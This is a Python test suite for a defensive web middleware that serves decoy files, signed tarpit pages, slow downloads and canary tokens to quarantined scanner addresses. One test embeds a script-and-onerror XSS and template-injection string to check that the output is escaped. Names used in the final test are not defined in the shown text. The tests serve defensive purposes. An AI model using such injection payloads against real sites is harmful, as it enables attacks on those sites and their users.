"""Follow-up pages and the reports that tie addresses together (Python). Pure in-process: no sockets are opened. The
ASGI and WSGI middlewares are called the way a server calls them, time is a clock the tests set (the event loop of the
slow-download tests runs on made-up time, so a 4-second download takes no time), and the rule server is a stubbed opener
that signs its answers with a made-up pairing secret. Every name, word, host and address in these tests is made up."""
import asyncio
import json
import os
import re
import sys
import time
import unittest

sys.path.insert(0, os.path.dirname(__file__))
from test_policy import RuleServer  # noqa: E402  (also clears REDME_SHIELD_* and puts the engine on the path)
import redmeshield as rs  # noqa: E402
from redmeshield import POLICY_CAPS, Shield, ShieldMiddleware, ShieldWSGIMiddleware, callback_host  # noqa: E402

HERE = os.path.dirname(__file__)
with open(os.path.join(HERE, "maze_vectors.json"), encoding="utf-8") as _fh:
    V = json.load(_fh)
IP = V["ip"]
OTHER = V["other_ip"]
CRAWLER = "66.249.66.1"
SIGNED = V["wall"] - 7200  # when the links of these tests were signed: longer ago than a quarantine lasts
LINK_RX = re.compile(r"/[a-z]+/[a-z]+/[0-9a-f]{47}(?:/[a-z0-9_.-]+)?")
PAGE_HEADERS = [("Cache-Control", "private, no-store"), ("X-Robots-Tag", "noindex, nofollow"), ("Content-Security-Policy", "default-src 'none'"),
                ("X-Content-Type-Options", "nosniff")]


class Clock:
    def __init__(self):
        self.wall = V["wall"]
        self.s = 1.0


def engine(section=None, local="on", stack="python", chain=None, **opts):
    """An engine with the section in force the way a signed policy puts it there, a fixed time and a clock the test moves."""
    opts.setdefault("seed", V["seed"])
    opts.setdefault("url", V["url"])
    s = Shield(**opts)
    t = Clock()
    s._mz_wall = lambda: t.wall
    s._mz_clock = lambda: t.s
    r = s._maze_try(V["section"] if section is None else section, mode=local, stack=stack, chain=chain)
    return s, t, r


def get(s, path, ip=IP, method="GET", query="", headers=None, **kw):
    d = s.decide_request(method, path, query, "app.example.com", ip, headers, **kw)
    drip = getattr(d, "drip", None)
    if drip is not None and drip.get("held"):
        drip["held"] = False   # decided, never written: nothing is in progress
        s._mz["active"] -= 1
    return d


def links_in(body, prefix):
    out = []
    for m in LINK_RX.findall(body.decode() if isinstance(body, bytes) else body):
        if m.startswith(prefix) and m not in out:
            out.append(m)
    return out


def enter(s, prefix, ip=IP, **kw):
    """The link a decoy carries for `ip` (which is quarantined by asking for the decoy)."""
    found = links_in(get(s, "/.env", ip, **kw)[2], prefix)
    return found[0] if found else ""


def walk(s, prefix, start, n, t=None, ip=IP):
    """Follows links breadth-first from `start`, `n` pages. Returns the pages."""
    queue, seen, pages = [start], {start}, []
    while queue and len(pages) < n:
        if t is not None:
            t.s += 2.1
        d = get(s, queue.pop(0), ip)
        pages.append(d)
        if d is None or d[0] != 200:
            continue
        for link in links_in(d[2], prefix):
            if link not in seen:
                seen.add(link)
                queue.append(link)
    return pages


def token(s, layer, cur, t=SIGNED, ip=IP, sid="ab12cd34"):
    return s._maze_token(t, s._orig(ip), sid, layer, cur)


def hold(s, ip):
    """Puts an address into the quarantine table directly (also one the engine itself would never quarantine)."""
    s._local_quarantine[ip] = time.monotonic() + 600.0


def rows(stack, stream, **match):
    return [p for p in V["expect"]["pages"] if p["stack"] == stack and p["stream"] == stream and all(p.get(k) == v for k, v in match.items())]


class TestVectors(unittest.TestCase):
    def test_every_page_byte_for_byte(self):
        for stack in ("node", "python", "go"):
            for stream in (False, True):
                s, t, r = engine(stack=stack)
                self.assertEqual(r["prefix"], V["expect"]["prefix"])
                self.assertEqual(s._orig(IP), V["expect"]["orig"])
                self.assertEqual(s._orig(OTHER), V["expect"]["other_orig"])
                s._quarantine_ip(IP)
                want = rows(stack, stream)
                self.assertGreaterEqual(len(want), 20)
                for p in want:
                    t.s += 61.0
                    self.assertEqual(token(s, p["layer"], p["cur"]), p["token"])
                    d = get(s, r["prefix"] + p["token"], _stream=stream)
                    self.assertEqual((d[0], d[1]), (200, p["ct"]))
                    if "drip" in p:
                        self.assertEqual({k: d.drip[k] for k in ("total", "bps", "ms")}, {k: p["drip"][k] for k in ("total", "bps", "ms")})
                        self.assertEqual(s._maze_drip_head(d.drip, 70).hex(), p["drip"]["head_hex"])
                        self.assertEqual(dict(d.headers)["Content-Disposition"], p["disposition"])
                    else:
                        self.assertEqual(d[2].decode(), p["body"], (stack, stream, p["layer"], p["cur"]))

    def test_the_line_a_decoy_gets(self):
        for path, body in V["expect"]["decoys"].items():
            s, _, _ = engine(stack="node")
            self.assertEqual(get(s, path)[2].decode(), body, path)
        self.assertNotIn(V["expect"]["prefix"], V["expect"]["decoys"]["/.git/head"])
        self.assertNotIn(V["expect"]["prefix"], V["expect"]["decoys"]["/.docker/config.json"])

    def test_both_canary_forms(self):
        plain = Shield(seed=V["seed"])
        tied, _, _ = engine(chain=V["chain"])
        c = V["expect"]["canary"]
        self.assertEqual(plain.mint_canary(IP, "/.env"), c["first"]["decoy"])
        self.assertEqual(plain.mint_canary(IP, "dlp"), c["first"]["dlp"])
        self.assertEqual(tied.mint_canary(IP, "/.env"), c["second"]["decoy"])
        self.assertEqual(tied.mint_canary(IP, "dlp"), c["second"]["dlp"])
        self.assertEqual(tied._canary_for(IP, "2", "abc"), c["second"]["maze"])
        # Every form is recognised by every engine with the seed, whatever is in force there.
        for eng in (plain, tied, Shield(seed=V["seed"])):
            self.assertEqual(len(eng._canary_in(c["first"]["decoy"])), 12)
            self.assertEqual(eng._canary_in(c["first"]["dlp"])[12:], "d")
            self.assertEqual(eng._canary_in(c["second"]["decoy"]), V["expect"]["orig"] + c["second"]["decoy"][13:17] + "o")
            self.assertEqual(eng._canary_in(c["second"]["dlp"])[12:], "p")
            self.assertEqual(eng._canary_in(c["second"]["maze"])[12:], "z")
            for tok in (c["first"]["decoy"], c["second"]["decoy"], c["second"]["maze"]):
                self.assertTrue(eng.verify_canary("Bearer " + tok))
        bad = c["second"]["decoy"][:-1] + ("1" if c["second"]["decoy"].endswith("0") else "0")
        self.assertEqual(plain._canary_in(bad), "")
        self.assertFalse(Shield(seed=V["seed"] + "x").verify_canary(c["second"]["decoy"]))

    def test_call_back_hosts(self):
        for p, q, want in V["expect"]["callback"]:
            self.assertEqual(callback_host(p, q, V["chain"]["oast"]), want, (p, q))


class TestSwitches(unittest.TestCase):
    def test_off_by_default_and_a_decoy_is_the_same_bytes(self):
        self.assertEqual(POLICY_CAPS, "p2;fleet1;dlp1;maze1;chain1")
        base = Shield(seed=V["seed"])
        want = get(base, "/.env")
        local = Shield(seed=V["seed"], maze="on")
        got = get(local, "/.env")
        self.assertEqual((tuple(got), got.headers), (tuple(want), want.headers))
        self.assertEqual(local.stats()["maze"]["mode"], "off")
        off, _, r = engine(local="off")
        self.assertEqual(r, {"mode": "off", "prefix": None})
        got = get(off, "/.env")
        self.assertEqual((tuple(got), got.headers), (tuple(want), want.headers))
        self.assertIs(get(off, V["expect"]["prefix"] + token(off, 1, 0)), off._forbidden, "a quarantined address gets the ordinary refusal")
        on, _, _ = engine()
        got = get(on, "/.env")
        self.assertTrue(got[2].startswith(want[2]))
        self.assertRegex(got[2][len(want[2]):].decode(), r"^[A-Z]+_[A-Z]+_URL=/[a-z]+/[a-z]+/[0-9a-f]{47}\n$")
        gone, _, _ = engine()
        gone._maze = None
        got = get(gone, "/.env")
        self.assertEqual((tuple(got), got.headers), (tuple(want), want.headers))

    def test_lower_mode_wins_and_limits_are_the_lowest_of_local_policy_and_fixed_maximum(self):
        self.assertEqual(engine(local="observe")[2]["mode"], "observe")
        self.assertEqual(engine(dict(V["section"], mode="observe"))[2]["mode"], "observe")
        self.assertEqual(engine(local="bogus")[2]["mode"], "off")

        def lim(limits, **opts):
            return engine(dict(V["section"], limits=limits), **opts)[0].stats()["maze"]["limits"]

        defaults = {"conc": 8, "per_ip_min": 30, "global_min": 600, "max_bytes": 65536, "drip_ms": 20000, "drip_bps": 512, "session_reqs": 400}
        self.assertEqual(lim({}), defaults)
        self.assertEqual(lim({"conc": 64, "per_ip_min": 120, "global_min": 6000, "max_bytes": 262144, "drip_ms": 60000, "drip_bps": 2048, "session_reqs": 2000}), defaults)
        self.assertEqual(lim({"conc": 9999}, maze_limits={"conc": 9999})["conc"], 64)
        self.assertEqual(lim({"conc": 64}, maze_limits={"conc": 32})["conc"], 32)
        self.assertEqual(lim({"per_ip_min": 60}, maze_limits={"per_ip_min": 100})["per_ip_min"], 60)
        self.assertEqual(lim({"conc": 1})["conc"], 1)
        self.assertEqual(lim({"max_bytes": 1024})["max_bytes"], 1024)
        self.assertEqual(lim({}, maze_limits={"conc": -4, "per_ip_min": "many", "global_min": 1.5})["conc"], 8)

    def test_a_central_address_only_on_the_connected_rule_server(self):
        s, _, _ = engine()
        self.assertEqual(s._maze["central"], [u for u in V["section"]["central"] if u.startswith("https://rules.example/")])
        self.assertEqual(engine(url="https://other.example")[0]._maze["central"], [V["section"]["central"][1]])
        self.assertEqual(engine(url="https://elsewhere.example")[0]._maze["central"], [])
        self.assertEqual(engine(url="http://rules.example")[0]._maze["central"], [], "never over plain http")
        none, _, r = engine(stack="node", url="https://elsewhere.example")
        none._quarantine_ip(IP)
        c1 = next(p for p in rows("node", False, layer=3) if "ZZ_HOOK=" in p["body"])
        page = get(none, r["prefix"] + token(none, 3, c1["cur"]))[2].decode()
        self.assertRegex(page, r"ZZ_HOOK=[a-z]+://[a-z]+:[a-z0-9]{4}_[0-9a-f]{32}@[a-z]+\.internal")
        self.assertNotIn(".example", page)


class TestWhoGetsAPage(unittest.TestCase):
    def test_the_way_in(self):
        s, t, r = engine()
        prefix = r["prefix"]
        link = enter(s, prefix)
        self.assertEqual(s.stats()["quarantine"]["ips"], 1)
        pages = walk(s, prefix, link, 25, t)
        self.assertEqual(len(pages), 25, "the pages go on")
        for p in pages:
            self.assertEqual(p[0], 200)
            self.assertEqual(p.headers, PAGE_HEADERS)
        st = s.stats()["maze"]
        self.assertEqual((st["served"], st["sessions"]), (25, 1))
        self.assertGreater(st["bytes"], 500)
        formats = set()
        for i in range(12):
            ip = f"45.40.0.{i + 1}"
            for p in walk(s, prefix, enter(s, prefix, ip), 6, t, ip):
                formats.add(p[1])
        self.assertGreaterEqual(len(formats), 4, formats)
        # Anything else this address asks for: the ordinary refusal, as before.
        self.assertIs(get(s, "/account"), s._forbidden)
        self.assertIs(get(s, prefix), s._forbidden)
        self.assertIs(get(s, prefix + "index.html"), s._forbidden)

    def test_a_link_that_does_not_verify_leaves_no_trace(self):
        s, _, r = engine()
        prefix = r["prefix"]
        good = prefix + token(s, 1, 0)
        at = len(prefix)
        bad = [
            good[:-1] + ("1" if good.endswith("0") else "0"),
            good[:at + 3] + ("1" if good[at + 3] == "0" else "0") + good[at + 4:],
            good + "0", good + "/", good + "/a/b", good + "/" + "a" * 41, good + "/a?b", good[:-1],
            prefix + "0" * 47, prefix + "z" * 47,
            prefix + token(Shield(seed="another-seed-0123456789abcdef"), 1, 0),
        ]
        for path in bad:
            self.assertIsNone(get(s, path, OTHER), path)
        st = s.stats()
        self.assertEqual([st["maze"]["served"], st["maze"]["refused_cap"], st["maze"]["observed"], st["maze"]["rotations"], st["blocked"], st["quarantine"]["ips"]], [0] * 6)
        # The same paths through the middlewares: the application is called, nothing is added to the response.
        for path in bad[:3]:
            for call in (wsgi, asgi):
                x = call(s, path, ip=OTHER)
                self.assertEqual((x["status"], x["body"], x["app_called"]), (404, b"app says no", True), path)
                self.assertEqual(sorted(x["headers"]), ["content-type"])
        s._quarantine_ip(IP)
        self.assertIs(get(s, bad[0]), s._forbidden)
        self.assertEqual(s.stats()["maze"]["refused_cap"], 0)

    def test_a_valid_link_from_an_address_that_is_not_quarantined(self):
        s, _, r = engine()
        link = r["prefix"] + token(s, 1, 0, ip=OTHER)
        for _ in range(5):
            self.assertIsNone(get(s, link, OTHER))
        st = s.stats()
        self.assertEqual((st["quarantine"]["ips"], st["maze"]["served"], st["maze"]["rotations"]), (0, 0, 0))
        self.assertIsNone(get(s, "/account", OTHER))

    def test_another_worker_with_the_same_seed(self):
        a, _, ra = engine()
        b, tb, _ = engine()
        link = enter(a, ra["prefix"])
        self.assertEqual(a.stats()["quarantine"]["ips"], 1)
        self.assertEqual(get(b, link)[0], 200)
        self.assertEqual(b.stats()["quarantine"]["ips"], 0, "nobody is quarantined by following a link")
        self.assertIsNone(get(b, "/account"), "and nothing else changes for this address on this worker")
        self.assertIsNone(get(b, link, OTHER))
        self.assertEqual(b.stats()["maze"]["rotations"], 1)
        tb.wall = V["wall"] + 1799
        self.assertEqual(get(b, link)[0], 200)
        tb.wall = V["wall"] + 1800
        self.assertIsNone(get(b, link))
        short, ts, _ = engine(quarantine_ttl=60.0)
        ts.wall = V["wall"] + 59
        self.assertEqual(get(short, link)[0], 200)
        ts.wall = V["wall"] + 60
        self.assertIsNone(get(short, link))
        esc, te, _ = engine(quarantine_escalate=True)
        te.wall = V["wall"] + 119
        self.assertEqual(get(esc, link)[0], 200)
        te.wall = V["wall"] + 120
        self.assertIsNone(get(esc, link))
        foreign, _, _ = engine(seed="another-seed-0123456789abcdef")
        self.assertIsNone(get(foreign, link))

    def test_a_worker_without_the_quarantine_needs_signature_address_and_age_together(self):
        b, tb, rb = engine()
        prefix = rb["prefix"]

        def fresh(**over):
            over.setdefault("t", V["wall"])
            return prefix + token(b, 1, 0, **over)

        good = fresh()
        # Signed here for this address a moment ago, but one character of the signature differs.
        self.assertIsNone(get(b, good[:-1] + ("1" if good.endswith("0") else "0")))
        # Signed by an engine with another seed, for this address, a moment ago.
        self.assertIsNone(get(b, prefix + token(Shield(seed="another-seed-0123456789abcdef"), 1, 0, t=V["wall"])))
        # A valid signature and a moment ago, but signed for another address.
        self.assertIsNone(get(b, fresh(ip=OTHER)))
        # A valid signature for this address, but older than a quarantine lasts (the link itself is good for a day).
        self.assertIsNone(get(b, fresh(t=V["wall"] - 1800)))
        st = b.stats()
        self.assertEqual((st["maze"]["served"], st["quarantine"]["ips"], st["blocked"]), (0, 0, 0))
        # All three fit: a page. The links in it carry the time of the first one, so following them renews nothing.
        page = get(b, good)
        self.assertEqual(page[0], 200)
        inner = [x for x in links_in(page[2], prefix) if x != good]
        self.assertTrue(inner)
        tb.s += 2.1
        self.assertEqual(get(b, inner[0])[0], 200)
        tb.wall = V["wall"] + 1800
        for link in inner:
            self.assertIsNone(get(b, link))
        self.assertEqual(b.stats()["quarantine"]["ips"], 0)
        self.assertIsNone(get(b, "/account"))

    def test_a_decoy_carries_the_link_only_for_an_address_quarantined_at_that_moment(self):
        s, _, r = engine()
        for i in range(1, 65):
            self.assertIn(r["prefix"].encode(), get(s, "/.env", f"45.50.0.{i}")[2], i)
        d = get(s, "/.env", "45.50.0.65")
        self.assertEqual(d[0], 200)
        self.assertNotIn(r["prefix"].encode(), d[2])
        self.assertEqual(s.stats()["quarantine"]["ips"], 64)

    def test_crawlers_allow_list_is_protected_private_addresses_and_the_qa_token(self):
        def page(s, prefix, ip, **kw):
            return get(s, prefix + token(s, 1, 0, ip=ip), ip, **kw)

        s, _, r = engine()
        self.assertTrue(s.crawler_of(CRAWLER))
        self.assertFalse(s._quarantine_ip(CRAWLER), "a crawler is not quarantined in the first place")
        hold(s, CRAWLER)
        self.assertIsNone(page(s, r["prefix"], CRAWLER))
        self.assertEqual(s.stats()["crawlers"]["by_rule"]["maze"], 1)
        self.assertEqual(s.stats()["maze"]["served"], 0)

        s, _, r = engine(allow_ips=[IP])
        hold(s, IP)
        self.assertIsNone(page(s, r["prefix"], IP))
        self.assertEqual(s.stats()["allowlisted"], 2, "counted where the page would have been, and where the refusal would have been")

        s, _, r = engine(is_protected=lambda req: req.get("user") == "paying")
        s._quarantine_ip(IP)
        self.assertIsNone(page(s, r["prefix"], IP, req={"user": "paying"}))
        self.assertEqual(s.stats()["protected_hits"], 2)
        self.assertEqual(page(s, r["prefix"], IP, req={"user": ""})[0], 200)

        for ip in ("10.1.2.3", "127.0.0.1", "192.168.1.9", "::1", "fd00::1", ""):
            s, _, r = engine()
            hold(s, ip)
            self.assertIsNone(page(s, r["prefix"], ip), ip)
            self.assertEqual(s.stats()["maze"]["served"], 0)

        s, _, r = engine(test_token="qa-token-0123456789abcdef")
        qa = {"x-redme-shield-test": "qa-token-0123456789abcdef"}
        self.assertNotIn(r["prefix"].encode(), get(s, "/.env", IP, headers=qa)[2])
        s._quarantine_ip(IP)
        self.assertIs(page(s, r["prefix"], IP, headers=qa), s._forbidden, "the QA request sees the quarantine, not a page")
        self.assertEqual(s.stats()["maze"]["served"], 0)

    def test_a_narrowed_quarantine_gets_no_link_and_no_page(self):
        s, _, r = engine()
        d = get(s, "/.env", IP, client_scope="198.51.100.9")
        self.assertNotIn(r["prefix"].encode(), d[2], "no link in the decoy")
        self.assertEqual(s.stats()["quarantine"]["scoped"], 1)
        link = r["prefix"] + token(s, 1, 0)
        self.assertIs(get(s, link, IP, client_scope="198.51.100.9"), s._forbidden)
        self.assertIsNone(get(s, link, IP, client_scope="198.51.100.10"), "another client behind the same address is not touched")
        s._quarantine_ip(IP)
        self.assertIs(get(s, link, IP, client_scope="198.51.100.10"), s._forbidden)
        self.assertEqual(s.stats()["maze"]["served"], 0)
        h = RuleServer(seed=V["seed"], maze="on", quarantine_scope="ip+ua")
        self.addCleanup(h.restore)
        self.assertFalse(h.s.stats()["maze"]["enabled"])
        self.assertNotIn("maze1", h.s._caps)

    def test_observe_counts_and_does_not_answer(self):
        for opts, how in (({}, {"local": "observe"}), ({}, {"section": dict(V["section"], mode="observe")}), ({"mode": "observe"}, {}), ({"mirage_mode": "observe"}, {})):
            s, _, r = engine(how.get("section"), local=how.get("local", "on"), **opts)
            s._quarantine_ip(IP)
            d = get(s, r["prefix"] + token(s, 1, 0))
            self.assertIs(d, None if opts.get("mode") == "observe" else s._forbidden)
            self.assertEqual((s.stats()["maze"]["observed"], s.stats()["maze"]["served"]), (1, 0), (opts, how))
        s, _, r = engine(local="observe")
        self.assertIn(r["prefix"].encode(), get(s, "/.env")[2])

    def test_expired_future_and_other_methods(self):
        s, t, r = engine()
        s._quarantine_ip(IP)
        link = r["prefix"] + token(s, 1, 0)
        self.assertEqual(get(s, link)[0], 200)
        self.assertEqual(get(s, link, method="HEAD")[0], 200)
        for method in ("POST", "PUT", "DELETE", "OPTIONS"):
            self.assertIs(get(s, link, method=method), s._forbidden, method)
        t.wall = SIGNED + 86400
        self.assertEqual(get(s, link)[0], 200, "the last second")
        t.wall = SIGNED + 86401
        self.assertIs(get(s, link), s._forbidden, "after 24 hours")
        t.wall = SIGNED - 301
        self.assertIs(get(s, link), s._forbidden, "issued in the future")
        t.wall = SIGNED - 300
        self.assertEqual(get(s, link)[0], 200, "five minutes of clock difference between workers")

    def test_a_link_used_from_another_address(self):
        h = RuleServer(seed=V["seed"], maze="on")
        self.addCleanup(h.restore)
        s = h.s
        s._mz_wall = lambda: V["wall"]
        s._maze_try(V["section"])
        link = s._maze["prefix"] + token(s, 1, 0)
        self.assertIsNone(get(s, link, OTHER), "not quarantined: no page")
        self.assertEqual(s.stats()["quarantine"]["ips"], 0, "and following the link quarantines nobody")
        self.assertEqual(s.stats()["maze"]["rotations"], 1)
        s._quarantine_ip(OTHER)
        self.assertEqual(get(s, link, OTHER)[0], 200)
        self.assertEqual(s.stats()["maze"]["rotations"], 2)
        told = [e for e in h.events if e.get("type") == "maze_rotate"]
        self.assertEqual(len(told), 1, "told once per address in ten seconds")
        self.assertEqual(told[0]["ip"], OTHER)


class TestLimits(unittest.TestCase):
    def test_per_address(self):
        s, t, r = engine(dict(V["section"], limits={"per_ip_min": 3}))
        s._quarantine_ip(IP)
        s._quarantine_ip(OTHER)
        link = r["prefix"] + token(s, 1, 0)
        for _ in range(3):
            t.s += 1.1
            self.assertEqual(get(s, link)[0], 200)
        t.s += 1.1
        self.assertIs(get(s, link), s._forbidden, "the fourth in a minute")
        self.assertEqual(get(s, r["prefix"] + token(s, 1, 0, ip=OTHER), OTHER)[0], 200, "another address has its own count")
        self.assertEqual(s.stats()["maze"]["refused_cap"], 1)
        t.s += 60.0
        self.assertEqual(get(s, link)[0], 200, "a minute later")

    def test_per_process_and_minute(self):
        s, t, r = engine(dict(V["section"], limits={"global_min": 5}))
        ok = 0
        for i in range(8):
            ip = f"45.20.0.{i + 1}"
            s._quarantine_ip(ip)
            t.s += 1.1
            if get(s, r["prefix"] + token(s, 1, 0, ip=ip), ip) is not s._forbidden:
                ok += 1
        self.assertEqual(ok, 5)
        self.assertEqual(s.stats()["maze"]["refused_cap"], 3)

    def test_per_process_and_second(self):
        s, t, r = engine(dict(V["section"], limits={"per_ip_min": 120, "global_min": 6000}), maze_limits={"per_ip_min": 120, "global_min": 6000})
        ok = 0
        for i in range(300):
            ip = f"45.21.{i >> 6}.{(i & 63) + 1}"
            s._quarantine_ip(ip)
            if get(s, r["prefix"] + token(s, 1, 0, ip=ip), ip) is not s._forbidden:
                ok += 1
        self.assertEqual(ok, 100, "no more than 100 pages start in one second, whatever the minute limit is")
        t.s += 1.0
        s._quarantine_ip(IP)
        self.assertEqual(get(s, r["prefix"] + token(s, 1, 0))[0], 200)

    def test_per_link(self):
        s, t, r = engine(dict(V["section"], limits={"session_reqs": 4}))
        s._quarantine_ip(IP)
        for i in range(4):
            t.s += 61.0
            self.assertEqual(get(s, r["prefix"] + token(s, 2, i))[0], 200)
        t.s += 61.0
        self.assertIs(get(s, r["prefix"] + token(s, 2, 5)), s._forbidden)
        self.assertEqual(get(s, r["prefix"] + token(s, 2, 5, sid="00000001"))[0], 200, "another decoy link has its own count")

    def test_the_size_of_one_answer(self):
        s, _, r = engine(dict(V["section"], limits={"max_bytes": 1024}), stack="go")
        s._quarantine_ip(IP)
        whole = next(p for p in rows("go", False, layer=2) if p["body"].startswith('{"items":[{"k"'))
        page = get(s, r["prefix"] + token(s, 2, whole["cur"]))[2]
        self.assertTrue(300 < len(page) <= 1024)
        self.assertEqual(len(json.loads(whole["body"])["items"]), 64)
        self.assertLess(len(json.loads(page)["items"]), 64, "a list is ended early, not cut in the middle")

    def test_what_is_counted_is_bounded(self):
        s, t, r = engine(dict(V["section"], limits={"global_min": 6000}), maze_limits={"global_min": 6000})
        for i in range(5000):
            ip = f"45.{30 + (i >> 14)}.{(i >> 6) & 255}.{(i & 63) + 1}"
            hold(s, ip)
            if i % 90 == 0:
                t.s += 1.0
            get(s, r["prefix"] + token(s, 1, 0, ip=ip, sid="%08x" % i), ip)
        self.assertLessEqual(len(s._mz["per_ip"]), 4096)
        self.assertEqual(s.stats()["maze"]["sessions"], 4096)


# ---- the response ------------------------------------------------------------------------------------------------------

def wsgi(shield, path, method="GET", ip=IP, headers=None):
    sent = {"status": None, "headers": None}
    called = []

    def app(environ, start_response):
        called.append(1)
        start_response("404 Not Found", [("Content-Type", "text/plain")])
        return [b"app says no"]

    def start_response(st, hs, exc_info=None):
        sent["status"], sent["headers"] = int(st[:3]), list(hs)

    environ = {"REQUEST_METHOD": method, "PATH_INFO": path, "QUERY_STRING": "", "HTTP_HOST": "app.example.com", "REMOTE_ADDR": ip}
    for k, v in (headers or {}).items():
        environ["HTTP_" + k.upper().replace("-", "_")] = v
    body = b"".join(ShieldWSGIMiddleware(app, shield)(environ, start_response))
    return {"status": sent["status"], "headers": {k.lower(): v for k, v in sent["headers"]}, "body": body, "app_called": bool(called)}


class MadeUpTimeLoop(asyncio.SelectorEventLoop):
    """An event loop whose clock is made up: where it would wait for a timer, the clock jumps there instead."""

    def __init__(self):
        super().__init__()
        self.now = 0.0
        real = self._selector.select

        def select(timeout=None):
            if timeout:
                self.now += timeout
            return real(0)

        self._selector.select = select

    def time(self):
        return self.now


def asgi(shield, path, method="GET", ip=IP, headers=None, script=None):
    """One request through the ASGI middleware on made-up time. `script(ctx)` may be a coroutine function that runs
    next to the request (to disconnect the client, for instance). Returns what the server was sent, with the time."""
    loop = MadeUpTimeLoop()
    sent = []
    called = []
    ctx = {"loop": loop, "sent": sent, "disconnect": None, "stall": None, "task": None}

    async def app(scope, receive, send):
        called.append(1)
        await send({"type": "http.response.start", "status": 404, "headers": [(b"content-type", b"text/plain")]})
        await send({"type": "http.response.body", "body": b"app says no"})

    async def send(msg):
        if ctx["stall"] is not None:
            await ctx["stall"].wait()
        sent.append((loop.time(), msg))

    async def receive():
        if ctx["disconnect"] is None:
            ctx["disconnect"] = asyncio.Event()
            return {"type": "http.request", "body": b"", "more_body": False}
        await ctx["disconnect"].wait()
        return {"type": "http.disconnect"}

    scope = {"type": "http", "method": method, "path": path, "query_string": b"", "client": (ip, 1234),
             "headers": [(b"host", b"app.example.com")] + [(k.encode(), v.encode()) for k, v in (headers or {}).items()]}

    async def go():
        ctx["task"] = asyncio.ensure_future(ShieldMiddleware(app, shield)(scope, receive, send))
        if script is not None:
            await script(ctx)
        await ctx["task"]
        ctx["tasks_left"] = len([x for x in asyncio.all_tasks() if x is not asyncio.current_task() and not x.done()])
        await asyncio.sleep(0)

    try:
        loop.run_until_complete(go())
    finally:
        loop.close()
    start = next((m for _, m in sent if m["type"] == "http.response.start"), None)
    pieces = [(at, m) for at, m in sent if m["type"] == "http.response.body"]
    return {"sent": sent, "status": start and start["status"], "headers": {bytes(k).decode().lower(): bytes(v).decode() for k, v in (start or {}).get("headers", [])},
            "body": b"".join(m.get("body", b"") for _, m in pieces), "pieces": pieces, "app_called": bool(called), "took": loop.time(),
            "ended": bool(pieces) and not pieces[-1][1].get("more_body", False), "tasks_left": ctx.get("tasks_left")}


class TestResponse(unittest.TestCase):
    def test_a_page_is_written_without_calling_the_application(self):
        s, _, r = engine(stack="node")
        s._quarantine_ip(IP)
        html = next(p for p in rows("node", True) if p["ct"].startswith("text/html"))
        for call in (wsgi, asgi):
            x = call(s, r["prefix"] + html["token"])
            self.assertFalse(x["app_called"], "the application is not called")
            self.assertEqual((x["status"], x["body"].decode()), (200, html["body"]))
            h = x["headers"]
            self.assertEqual((h["cache-control"], h["x-robots-tag"], h["content-security-policy"], h["x-content-type-options"]),
                             ("private, no-store", "noindex, nofollow", "default-src 'none'", "nosniff"))
            self.assertNotIn("set-cookie", h)
            self.assertNotIn("location", h)
            self.assertEqual(h["content-length"], str(len(html["body"])))
            head = call(s, r["prefix"] + html["token"], method="HEAD")
            self.assertEqual((head["status"], head["body"]), (200, b""))

    def test_pages_are_text_and_links_back_into_the_pages(self):
        hostile = dict(V["section"], notice="</p><script>alert(1)</script><img src=//x.example/a onerror=x> \"' & {{7*7}} ${x}")
        escaped = "".join("&#%d;" % ord(c) if c in "&<>\"'" else c for c in hostile["notice"])
        for stack in ("node", "python", "go"):
            s, t, r = engine(hostile, stack=stack)
            s._quarantine_ip(IP)
            for layer in range(1, 5):
                for cur in range(8):
                    t.s += 61.0
                    d = get(s, r["prefix"] + token(s, layer, cur))
                    self.assertEqual(d[0], 200)
                    b = d[2].decode()
                    if d[1].startswith(("text/html", "application/xml")):
                        if layer != 2:
                            self.assertIn(escaped, b, "the notice, escaped")
                        self.assertIsNone(re.search(r"<script|<img|<iframe|<link|<object|<embed|<form|<style|onerror|javascript:|http-equiv|src=", b.replace(escaped, ""), re.I), b[:300])
                        for m in re.findall(r'(?:href|src|action)="([^"]*)"', b):
                            self.assertTrue(m.startswith(r["prefix"]), m)
                    if d[1].startswith("application/json"):
                        self.assertIsInstance(json.loads(b), dict)
                    text = re.sub(r"&#\d+;", "", b.replace(hostile["notice"], ""))
                    for m in re.findall(r'[a-z]+://[^\s"<]+', text):
                        self.assertTrue(m.startswith("https://rules.example/c/tr1_") or re.match(r"[a-z]+://[a-z]+:[a-z0-9]{4}_[0-9a-f]{32}@[a-z]+\.internal[:/]", m), m)

    def test_a_slow_download_one_piece_a_second_then_the_end(self):
        s, _, r = engine()
        s._quarantine_ip(IP)
        row = rows("python", True, layer=4)[0]
        x = asgi(s, r["prefix"] + row["token"] + "/made-up.bin")
        self.assertFalse(x["app_called"])
        self.assertEqual((x["status"], x["headers"]["content-type"], x["headers"]["content-disposition"]), (200, "application/octet-stream", 'attachment; filename="Made-Up.bin"'))
        self.assertNotIn("content-length", x["headers"])
        data = [(at, m) for at, m in x["pieces"] if m["body"]]
        self.assertEqual([round(at, 3) for at, _ in data], [0.0, 1.0, 2.0, 3.0], "the first piece at once, then one a second")
        self.assertEqual([len(m["body"]) for _, m in data], [64, 64, 64, 64])
        self.assertEqual(len(x["body"]), row["drip"]["total"])
        self.assertEqual(x["body"][:70].hex(), row["drip"]["head_hex"])
        self.assertTrue(x["ended"], "the response is ended")
        self.assertEqual((s.stats()["maze"]["active"], x["tasks_left"]), (0, 0))
        self.assertEqual(s.stats()["maze"]["bytes"], row["drip"]["total"])
        head = asgi(s, r["prefix"] + row["token"], method="HEAD")
        self.assertEqual((head["status"], head["body"], head["took"]), (200, b"", 0.0))
        self.assertEqual(s.stats()["maze"]["active"], 0)

    def test_a_slow_download_as_many_at_once_as_the_limit_says(self):
        s, _, r = engine()  # conc: 2 in the shared section
        s._quarantine_ip(IP)
        row = rows("python", True, layer=4)[0]
        seen = {}

        async def more(ctx):
            # two are running (this one and one more), a third is refused, a page that is not a slow download is not
            other = asyncio.ensure_future(ShieldMiddleware(None, s)(dict(SCOPE, path=r["prefix"] + row["token"]), ctx_receive(), ctx_send(seen, "b")))
            await asyncio.sleep(0.1)
            seen["active"] = s.stats()["maze"]["active"]
            await ShieldMiddleware(None, s)(dict(SCOPE, path=r["prefix"] + row["token"]), ctx_receive(), ctx_send(seen, "c"))
            seen["page"] = get(s, r["prefix"] + token(s, 1, 0))
            await other

        x = asgi(s, r["prefix"] + row["token"], script=more)
        self.assertEqual(seen["active"], 2)
        self.assertEqual(seen["c"][0]["status"], 403, "the third at once: the ordinary refusal")
        self.assertEqual(seen["c"][1]["body"], b"Forbidden")
        self.assertEqual(seen["page"][0], 200)
